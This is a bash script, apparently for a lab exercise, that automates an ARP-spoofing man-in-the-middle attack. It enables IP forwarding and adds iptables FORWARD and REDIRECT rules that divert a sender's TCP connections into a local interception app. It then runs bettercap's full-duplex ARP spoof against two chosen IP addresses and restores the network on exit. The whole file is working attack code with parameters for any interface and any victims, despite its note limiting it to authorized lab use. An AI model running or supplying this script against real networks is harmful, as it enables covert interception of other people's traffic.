#!/usr/bin/env bash
# =============================================================================
# spoof.sh — run the whole ARP-spoofing MITM setup from ONE terminal command.
#
# Authorized lab use only (your own / isolated network with a consenting peer).
#
# It: enables IP forwarding, adds the FORWARD-ACCEPT rule (Docker-safe), adds the
# iptables REDIRECT that diverts the sender's connection into the MITM app,
# flushes conntrack, then starts bettercap's ARP spoof. On Ctrl+C it restores
# everything automatically.
#
# Usage:
#   sudo ./spoof.sh <iface> <sender_ip> <receiver_ip> [receiver_port] [listen_port]
# Example:
#   sudo ./spoof.sh wlo1 10.156.170.31 10.156.170.176 12348
#
# The sender dials the RECEIVER at <receiver_port>; iptables redirects those
# connections into the MITM app at <listen_port> (default: same as the receiver
# port). The MITM app must be running AND already listening on <listen_port>
# (press "Start intercepting" first) — otherwise the redirected connection is
# reset and the sender reports "connection forcibly closed" (WinError 10054).
# =============================================================================
set -u

IFACE="${1:-}"; SENDER="${2:-}"; RECEIVER="${3:-}"
PORT_R="${4:-12348}"          # port the SENDER dials on the receiver
PORT_L="${5:-$PORT_R}"        # port the MITM app listens on (redirect target)

if [ -z "$IFACE" ] || [ -z "$SENDER" ] || [ -z "$RECEIVER" ]; then
  echo "usage: sudo $0 <iface> <sender_ip> <receiver_ip> [receiver_port] [listen_port]"
  echo "example: sudo $0 wlo1 10.156.170.31 10.156.170.176 12348"
  exit 1
fi
if [ "$(id -u)" -ne 0 ]; then
  echo "run me with sudo, e.g.  sudo $0 $IFACE $SENDER $RECEIVER $PORT_R $PORT_L"
  exit 1
fi

if command -v ss >/dev/null 2>&1; then
  if ! ss -ltn 2>/dev/null | awk 'NR > 1 {print $4}' | grep -qE "[:.]$PORT_L$"; then
    echo "[!] nothing is listening on TCP port $PORT_L on this laptop."
    echo "    Start the MITM app and press 'Start intercepting' FIRST, then run me again."
    echo "    Without a listener, iptables redirects the sender's fresh connection to a"
    echo "    closed port, the sender is reset (WinError 10054), and nothing is captured."
    exit 1
  fi
fi

cleanup() {
  echo
  echo "[*] restoring the network ..."
  iptables -t nat -D PREROUTING -i "$IFACE" -p tcp --dport "$PORT_R" -j REDIRECT --to-port "$PORT_L" 2>/dev/null
  iptables -D FORWARD -i "$IFACE" -o "$IFACE" -j ACCEPT 2>/dev/null
  sysctl -w net.ipv4.ip_forward=0 >/dev/null 2>&1
  systemctl restart NetworkManager 2>/dev/null
  echo "[*] done — victims are back to normal."
}
trap cleanup EXIT INT TERM

echo "[*] IP forwarding on"
sysctl -w net.ipv4.ip_forward=1 >/dev/null

echo "[*] FORWARD ACCEPT on $IFACE (Docker-safe)"
iptables -I FORWARD -i "$IFACE" -o "$IFACE" -j ACCEPT

echo "[*] REDIRECT tcp/$PORT_R -> local port $PORT_L (MITM app)"
iptables -t nat -A PREROUTING -i "$IFACE" -p tcp --dport "$PORT_R" -j REDIRECT --to-port "$PORT_L"

if command -v conntrack >/dev/null 2>&1; then
  conntrack -F >/dev/null 2>&1 && echo "[*] conntrack flushed (old flows re-evaluated)"
else
  echo "[!] 'conntrack' not installed — if the sender was already streaming, Stop→Start it."
fi

if ! command -v bettercap >/dev/null 2>&1; then
  echo "[!] bettercap not found. Install it (sudo apt install -y bettercap) or run your own"
  echo "    arpspoof. The iptables/forwarding above are already set."
  echo "[*] press Ctrl+C to restore the network."
  sleep infinity
fi

echo
echo "============================================================"
echo "  Listener detected on port $PORT_L — good."
echo "  In the MITM GUI use listen port $PORT_L and receiver port $PORT_R."
echo "  On the SENDER, set Receiver IP = $RECEIVER (the REAL receiver)"
echo "  and port = $PORT_R, then Stop→Start the sender so a fresh"
echo "  connection hits the redirect."
echo "  The RECEIVER must be in 'Start listening'."
echo "  Press Ctrl+C here to STOP the attack and restore the network."
echo "============================================================"
echo

bettercap -iface "$IFACE" -eval \
  "set arp.spoof.internal true; set arp.spoof.targets $SENDER,$RECEIVER; set arp.spoof.fullduplex true; arp.spoof on"
